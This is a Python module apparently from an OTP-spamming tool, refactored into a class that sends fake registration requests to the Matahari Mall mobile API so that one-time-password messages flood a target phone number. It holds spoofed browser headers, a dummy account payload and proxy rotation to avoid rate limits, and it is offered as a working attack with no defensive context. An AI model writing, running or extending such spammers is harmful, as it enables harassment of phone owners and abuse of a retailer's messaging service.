"""
Matahari Mall OTP spammer (Indonesia).
Refactored from original src/matahari.py.
"""
import requests
from src.base import BaseSpammer


class MatahariSpammer(BaseSpammer):
    name = "Matahari"
    country = "ID"

    _URL = "https://thor.matahari.com/MatahariMobileAPI/register"
    _HEADERS = {
        "Host": "thor.matahari.com",
        "modulecode": "MR",
        "origin": "https://www.matahari.com",
        "content-type": "application/json",
        "accept": "application/json, text/plain, */*",
        "clientid": "mds_mweb",
        "user-agent": "Mozilla/5.0 (Linux; Android 8.1.0; Redmi 5A) AppleWebKit/537.36 Chrome/71.0 Mobile Safari/537.36",
        "sessionid": "1595084426451",
        "save-data": "on",
        "referer": "https://www.matahari.com/register",
        "accept-language": "id-ID,id;q=0.9,en-US;q=0.8",
    }

    def send(self, phone: str) -> bool:
        data = {
            "emailAddress": "noobie@mail.com",
            "firstName": "Noobie",
            "lastName": "Gans",
            "mobileNumber": phone,
            "mccCardNumber": "",
            "password": "asecc123",
            "referralCode": "",
            "dateOfBirth": "09-05-1993",
            "gender": "Male",
            "registrationType": "N",
        }
        try:
            proxies = None
            if self.proxy:
                p = self.proxy.get_proxy()
                if p:
                    proxies = {"http": p, "https": p}
            r = requests.post(self._URL, headers=self._HEADERS, json=data, proxies=proxies, timeout=10)
            return "eror" not in r.text
        except Exception:
            return False
